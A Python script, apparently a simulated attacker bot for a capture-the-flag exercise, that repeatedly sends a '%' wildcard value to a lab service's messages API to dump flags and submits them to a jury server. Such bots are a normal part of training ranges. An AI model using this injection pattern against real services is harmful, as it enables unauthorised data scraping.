import os
import re
import time
import requests

JURY_FLAGS_URL = os.environ.get("JURY_FLAGS_URL", "http://10.60.0.10/flags")
TEAM_TOKEN = os.environ.get("TEAM_TOKEN", "team2-token")
TARGET = os.environ.get("TARGET", "10.60.1.10")
INTERVAL = int(os.environ.get("INTERVAL", "30"))
FLAG_RE = re.compile(os.environ.get("FLAG_REGEX", r"[A-Z0-9]{31}="))


def attack_smp():
    try:
        r = requests.get(f"http://{TARGET}:7000/api/messages", params={"message_id": "%"}, timeout=6)
        flags = list(set(FLAG_RE.findall(r.text)))
        if flags:
            resp = requests.put(
                JURY_FLAGS_URL,
                headers={"X-Team-Token": TEAM_TOKEN},
                json=flags,
                timeout=6,
            )
            print(f"[enemy-bot] SMP found={len(flags)} submit={resp.status_code} {resp.text[:160]}", flush=True)
        else:
            print(f"[enemy-bot] SMP status={r.status_code} found=0", flush=True)
    except Exception as e:
        print(f"[enemy-bot] SMP err: {e}", flush=True)


if __name__ == "__main__":
    time.sleep(5)
    while True:
        attack_smp()
        time.sleep(INTERVAL)
